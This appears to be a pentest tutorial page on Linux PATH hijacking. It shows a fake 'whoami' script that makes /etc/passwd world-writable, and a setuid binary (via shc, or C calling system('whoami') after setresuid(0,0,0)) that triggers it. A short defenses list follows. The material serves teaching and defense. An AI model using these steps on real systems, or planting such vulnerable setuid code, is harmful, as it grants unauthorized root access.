# Path Hijacking / Path Abusing

Path Hijacking is a method used to execute malicious binaries by manipulating the sequence of directories in the `$PATH` environment variable. This can lead to inadvertent execution of attacker-controlled scripts or binaries.

## Displaying Environment Information

- Check your current executable path:

```bash
echo $PATH
```

- Displays paths searched for executable files.

## Manipulating PATH

- Add `/tmp` at the start of `$PATH`:

```bash
export PATH=/tmp:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

- Placing `/tmp` first means any matching binary here is executed before system binaries.

## Deploying the Malicious Script

- Create a fake `whoami` script:

```bash
vim /tmp/whoami
```

```bash
#!/bin/bash
chmod 777 /etc/passwd
chmod +x /tmp/whoami
ls -lh /tmp/whoami
```

- This script, when executed, makes `/etc/passwd` world-writable if run as root.

## Triggering Path Hijacking

- If a root or setuid binary runs `whoami`:

```bash
/opt/user_hello
```

```bash
ls -lh /etc/passwd
```

- The output will show if `/etc/passwd` permissions have changed, verifying the attack.

## Creating Custom Binaries

- Install necessary development tools and the shc compiler:

```bash
yum install glibc-devel
```

```bash
yum install shc
```

- Installs C development libraries and the `shc` tool used for compiling scripts.

### Writing the Bash Script

- Create a simple Bash script:

```bash
vim user_hello.sh
```

- Paste the following lines into the file:

```bash
#!/bin/bash
echo "Hello"
whoami
```

- Saves and closes the script. This script prints "Hello" and outputs the current username.

### Compiling the Script with shc

- Use `shc` to compile the script:

```bash
shc -f user_hello.sh
```

- This generates two files:

- `user_hello.sh.x.c`: The C source code generated from the shell script
- `user_hello.sh.x`: The binary executable.[^4][^8]

### Inspecting the Generated Files

- Check the type of the binary file:

```bash
file user_hello.sh.x
```

- You should see output identifying it as an ELF (Linux binary) executable.

- Rename the binary for clarity:

```bash
mv user_hello.sh.x user_hello
```

- Verify the renamed file:

```bash
file user_hello
```

- Confirms `user_hello` is an executable binary file.

### Permission Changes and Setuid

- (Optional) Set the binary to run with elevated privileges:

```bash
chmod 4755 /opt/user_hello
```

- Sets setuid permission so it can run as the file owner (e.g., root) if applicable.

### Inspecting the Binary

- View embedded strings in the binary:

```bash
strings /opt/user_hello
```

- Shows readable text within the binary, including remnants of the original script commands.


### Alternatively, a C binary can run `whoami` using:

```bash
vim whoami.c
```

```c
int main (void){
    setresuid(0, 0, 0);
    system("whoami");
}
```

- This will execute whichever `whoami` is found first in `$PATH`, demonstrating path hijacking.

## Defenses Against Path Hijacking

- Use absolute paths in scripts and binaries with elevated privileges.
- Do not use `system()` calls with loose path resolution in privileged code.
- Restrict write access for directories listed in privileged `$PATH`.
- Carefully review the environment before running any privileged scripts.

## References

- [Path Hijacking - OWASP](https://owasp.org/www-community/attacks/PATH_Environment_Variable_Attack)
- [How to exploit \$PATH variable - Pentest Lab](https://pentestlab.blog/2012/12/17/path-environment-variable/)
- [Markdown Technical Writing Example](https://developers.google.com/tech-writing/one/markdown)
- [Markdown Style Guide - Google](https://google.github.io/styleguide/docguide/style.html)

## Related
- [Exploiting Shared Library Misconfigurations](Exploiting-Shared-Library-Misconfigurations.md) — sibling SUID escalation
- [Finding and Reviewing SUID SGID](../Finding-and-Reviewing-SUID-SGID.md) — locate vulnerable SUID binary
- [Cron (Path)](../../Cron-Jobs-and-Systemd-Timers/Cron-(Path).md) — same PATH-hijack concept in cron
- [Sudo Custom binaries scripts Privilege Escalation](../../SUDO-Privilege-Escalation/Sudo-Custom-binaries-scripts-Privilege-Escalation.md) — PATH abuse via sudo
- [SUID Privilege Escalation](SUID-Privilege-Escalation.md) — parent SUID overview
